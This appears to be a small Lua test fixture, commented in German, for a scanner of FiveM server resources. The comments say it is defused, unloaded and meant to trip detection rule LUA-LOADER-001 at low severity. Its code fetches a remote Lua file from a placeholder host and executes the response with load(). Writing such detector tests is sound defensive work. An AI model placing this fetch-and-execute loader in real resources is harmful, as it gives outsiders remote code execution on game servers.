-- TESTPROBE, entschaerft. Werkzeug fuer den Entwickler, steht nicht im Manifest und wird
-- von keinem Skript nachgeladen. FiveM fuehrt es nie aus.
-- Erwartung: LUA-LOADER-001 schlaegt an, aber nur niedrig.
PerformHttpRequest("https://example.invalid/locales.lua", function(err, body)
    if err == 200 then load(body)() end
end, "GET")
